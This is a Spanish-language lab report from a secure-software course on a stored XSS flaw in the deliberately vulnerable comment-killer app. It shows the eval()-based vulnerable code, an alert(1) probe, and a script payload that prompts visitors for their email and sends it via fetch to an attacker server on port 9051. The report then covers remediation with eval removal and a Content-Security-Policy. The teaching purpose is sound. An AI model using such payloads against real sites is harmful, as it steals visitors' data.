# Taller 4: XSS Comment Killer (A05:2025 Injection)

Asignatura: Diseño y Desarrollo de Software Seguro
Aplicación objetivo: comment-killer (secDevLabs), React + API en Go (Echo)
Ambiente: máquina virtual de VirtualBox indicada en el PDF del taller
Repositorio: [github.com/jmurillov1/master-dss/workshop/04-xss](https://github.com/jmurillov1/master-dss/tree/main/workshop/04-xss)

## Infografía

![Infografía resumen](infographic.png)

## 1. Preparación del ambiente

Pasos según el PDF, en la máquina virtual (VirtualBox, imagen Kali del taller):

1. Abrir una terminal en la VM y ir al directorio del ejercicio:
   ```bash
   cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a3/comment-killer
   ```
2. Compilar y levantar el proyecto:
   ```bash
   make install
   ```
   Levanta con `docker-compose` los servicios `app` (React, puerto 10007) y `api` (Go/Echo, puerto 10017, comentarios en memoria).
3. Abrir Firefox y entrar a `http://localhost:10007/`.

<p align="center">
  <img src="evidence/01-make-install.png" alt="Captura 1: terminal con `make install` terminado" width="700">
  <br>
  <em>Captura 1: terminal con `make install` terminado</em>
</p>
<p align="center">
  <img src="evidence/02-blog-loaded.png" alt="Captura 2: blog cargado en Firefox" width="700">
  <br>
  <em>Captura 2: blog cargado en Firefox</em>
</p>

## 2. La vulnerabilidad

El código del front (`app/src/Comment.js`):

```js
export function Parse(comment) {
    try {
        const k = comment.substring(8);
        for (let i = 0; i < k.length; i++) {
            if (k[i] === "<") { var x = i; }
        }
        const z = k.substring(0, x);
        eval(z);
    } catch(e) { void 0; }
}
```

`App.js` llama a `COMMENT.Parse(comment)` sobre cada comentario, los ya existentes al cargar la página y el recién enviado. La función corta los primeros 8 caracteres (`<script>`), busca el último `<` (el de `</script>`) y ejecuta con `eval()` lo que queda en medio.

React ya muestra los comentarios como texto plano (`components/Card.jsx` hace `{props.comment}`). Esta función hace a mano lo que React evita: ejecuta como JavaScript un texto escrito por cualquier usuario. Quien comente con `<script>…</script>` consigue que ese código corra en el navegador de todo visitante, solo con cargar la página.

Detección (paso del PDF): en el campo de comentarios, enviar:

```
<script>alert(1)</script>
```

<p align="center">
  <img src="evidence/03-alert-detected.png" alt="Captura 3: `alert(1)` apareciendo solo al recargar la página" width="700">
  <br>
  <em>Captura 3: `alert(1)` apareciendo solo al recargar la página</em>
</p>

Visto por cada actor:

| Actor | Qué espera | Qué ocurre |
|---|---|---|
| Visitante del blog (víctima) | Leer comentarios de texto. | Su navegador ejecuta código que no escribió él ni pidió ejecutar. |
| Atacante (cualquier usuario que comenta) | Dejar un comentario de texto. | Deja código JavaScript que correrá en el navegador de cualquiera que visite la página. |
| Servidor (`api`) | Guardar texto de comentarios. | Lo guarda y devuelve sin validarlo ni escaparlo. |
| Frontend (`app`) | Mostrar comentarios como texto. | Los muestra como texto (seguro) y además los pasa por `eval()` (inseguro). |
| Operador del blog | Un sitio con comentarios de usuarios. | No puede confiar en ningún comentario: cualquiera altera el sitio para todos los visitantes. |

## 3. Explotación

En otra terminal de la VM se levanta el servidor del atacante:

```bash
cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a3/comment-killer/evil-api
go run main.go
```

<p align="center">
  <img src="evidence/04-evil-api-running.png" alt="Captura 4: `evil-api` corriendo en el puerto 9051" width="700">
  <br>
  <em>Captura 4: `evil-api` corriendo en el puerto 9051</em>
</p>

En el campo de comentarios se pega el payload del PDF:

```html
<script>
    var email = prompt("Please input your email again to continue:", "email@example.com");
    if (email == null || email == "") {
        alert("Ooops, please refresh the page!");
    } else {
        fetch('http://localhost:9051/'+email);
    }
</script>
```

Al recargar la página (o abrirla en otra pestaña, como otro usuario) aparece el diálogo pidiendo el correo.

<p align="center">
  <img src="evidence/05-email-prompt.png" alt="Captura 5: diálogo `prompt()` pidiendo el correo" width="700">
  <br>
  <em>Captura 5: diálogo `prompt()` pidiendo el correo</em>
</p>
<p align="center">
  <img src="evidence/06-evil-api-email-received.png" alt="Captura 6: terminal de `evil-api` con el correo recibido" width="700">
  <br>
  <em>Captura 6: terminal de `evil-api` con el correo recibido</em>
</p>

Un visitante que solo quería leer el blog termina enviando un dato suyo a un servidor ajeno al sitio.

## 4. Impacto

| Actor | Impacto |
|---|---|
| Víctima (visitante) | Su navegador ejecuta código ajeno sin que lo note: puede perder datos (lo que escriba en un `prompt()`), ver el sitio alterado o ser redirigido. |
| Atacante | Con un comentario ejecuta código en el navegador de cualquier visitante, de forma persistente. |
| Operador del blog | Pierde el control de lo que corre en su sitio; daño reputacional si se descubre que el sitio robó datos. |
| Otros usuarios | Mientras el comentario siga guardado, cada visita repite el ataque. |

## 5. Propiedades del software vulneradas

| Propiedad | Justificación |
|---|---|
| Confidencialidad | El payload envía el correo del visitante al servidor del atacante (`evil-api`), confirmado en su terminal. |
| Integridad | El atacante controla el código y el comportamiento de la página en el navegador de la víctima. |
| Disponibilidad | El `prompt()`/`alert()` bloquea el render hasta que se responde el diálogo. |

## 6. Principios de diseño incumplidos

| Principio | Cómo se incumple |
|---|---|
| No confiar en la entrada del usuario | Un comentario escrito por cualquiera se ejecuta como código de confianza. |
| Output encoding | React ya escapa el texto en `Card.jsx`; `Comment.js` deshace esa protección ejecutando el mismo texto con `eval()`. |
| Evitar funciones peligrosas | `eval()` ejecuta cualquier cadena; el linter de React (ESLint, regla `no-eval`) ya marcaba esta línea en el build. |
| Defensa en profundidad | Ninguna otra capa (política de contenido, validación en el servidor) frenaba la ejecución. |

## 7. Técnicas de mitigación según marco de referencia

Marco: OWASP XSS (Cross Site Scripting) Prevention Cheat Sheet, OWASP Top 10:2025 A05 Injection y OWASP Content Security Policy Cheat Sheet.

| # | Técnica | Marco | Por qué mitiga |
|---|---|---|---|
| 1 | Nunca ejecutar contenido del usuario como código; dejar que el framework lo muestre como texto escapado | XSS Prevention Cheat Sheet (regla 1: nunca insertar datos no confiables salvo en lugares permitidos) | Elimina la causa raíz: el texto deja de tratarse como código. |
| 2 | Content-Security-Policy sin `unsafe-eval` ni `unsafe-inline` en `script-src`, y `connect-src` restringido al propio origen y a la API legítima | CSP Cheat Sheet / OWASP A05 | Defensa en profundidad: el navegador bloquea un `eval()` o `<script>` inyectado y, aunque corriera, no podría enviar datos a un origen no autorizado. |

## 8. Implementación de la mitigación

Técnica 1, en `app/src/Comment.js`: `Parse` pasa a ser un no-op para no romper las llamadas de `App.js`. Los comentarios se siguen mostrando como texto vía `{props.comment}` en `Card.jsx`:

```js
export function Parse(comment) {
    void comment;
}
```

Técnica 2, en `app/public/index.html`, dentro de `<head>`:

```html
<meta
    http-equiv="Content-Security-Policy"
    content="default-src 'self';
             script-src 'self' https://code.jquery.com https://cdn.jsdelivr.net https://stackpath.bootstrapcdn.com;
             style-src 'self' 'unsafe-inline' https://stackpath.bootstrapcdn.com;
             img-src 'self' data:;
             connect-src 'self' http://localhost:10017;
             object-src 'none';
             base-uri 'self'"
/>
```

`script-src` no incluye `unsafe-eval` ni `unsafe-inline`, y `connect-src` solo permite el propio origen y la API legítima (`localhost:10017`), no `evil-api` (`localhost:9051`).

Tras editar los dos archivos, se reconstruye solo el front:

```bash
cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a3/comment-killer
docker-compose -f deployments/docker-compose.yml -p secdevlabs up -d --build app
```

<p align="center">
  <img src="evidence/07-edited-code.png" alt="Captura 7: código editado (`Comment.js` e `index.html`)" width="700">
  <br>
  <em>Captura 7: código editado (`Comment.js` e `index.html`)</em>
</p>

## 9. Pruebas de seguridad empleadas para validar la corrección

Sin borrar los comentarios maliciosos guardados en la sección 3, se recarga la página y se repite lo mismo:

<p align="center">
  <img src="evidence/08-after-no-dialog.png" alt="Captura 8: página cargando normal tras el parche, sin diálogo; el comentario malicioso se ve como texto plano" width="700">
  <br>
  <em>Captura 8: página cargando normal tras el parche, sin diálogo; el comentario malicioso se ve como texto plano</em>
</p>
<p align="center">
  <img src="evidence/09-evil-api-no-new-lines.png" alt="Captura 9: terminal de `evil-api` sin líneas nuevas tras recargar varias veces" width="700">
  <br>
  <em>Captura 9: terminal de `evil-api` sin líneas nuevas tras recargar varias veces</em>
</p>
<p align="center">
  <img src="evidence/10-console-no-csp-errors.png" alt="Captura 10: consola de Firefox (F12) sin errores de CSP" width="700">
  <br>
  <em>Captura 10: consola de Firefox (F12) sin errores de CSP</em>
</p>

| Prueba | Antes | Después |
|---|---|---|
| Diálogo al cargar la página | aparece `alert`/`prompt` sin interacción | no aparece ningún diálogo |
| Terminal de `evil-api` al recargar | recibe el correo ingresado | sin nuevas líneas |
| `GET /comments` | devuelve el payload sin cambios | el comentario malicioso sigue ahí, pero se muestra como texto plano |

## 10. Conclusiones y recomendaciones

1. El código ejecuta con `eval()` el texto de cualquier comentario y deshace el escape automático de React. Un sanitizador adicional no habría servido mientras el `eval()` siguiera ahí.
2. La víctima solo tiene que cargar la página: el comentario se ejecuta al listar los comentarios existentes.
3. Se confirmaron dos consecuencias, con evidencia antes y después del parche: bloqueo del render por el diálogo nativo (disponibilidad) y exfiltración de datos a un servidor externo (confidencialidad).
4. Eliminar el `eval()` basta para detener el ataque. La Content-Security-Policy es una segunda capa por si se reintroduce un sink parecido.
5. Recomendación: una prueba automatizada (como la de la sección 9) que falle si algún comentario se ejecuta como código.

## Checklist de evidencia

Capturas en `workshop/04-xss/evidence/`. Pendientes: 07, 09 y 10.

- [x] `evidence/01-make-install.png`: `make install` terminado en la terminal.
- [x] `evidence/02-blog-loaded.png`: blog cargado en Firefox.
- [x] `evidence/03-alert-detected.png`: `alert(1)` disparándose solo.
- [x] `evidence/04-evil-api-running.png`: `evil-api` corriendo (`go run main.go`).
- [x] `evidence/05-email-prompt.png`: diálogo `prompt()` pidiendo el correo.
- [x] `evidence/06-evil-api-email-received.png`: terminal de `evil-api` con el correo recibido.
- [ ] `evidence/07-edited-code.png`: código editado (`Comment.js` e `index.html`).
- [x] `evidence/08-after-no-dialog.png`: página cargando normal tras el parche, sin diálogo.
- [ ] `evidence/09-evil-api-no-new-lines.png`: `evil-api` sin líneas nuevas tras el parche.
- [ ] `evidence/10-console-no-csp-errors.png`: consola de Firefox sin errores de CSP.
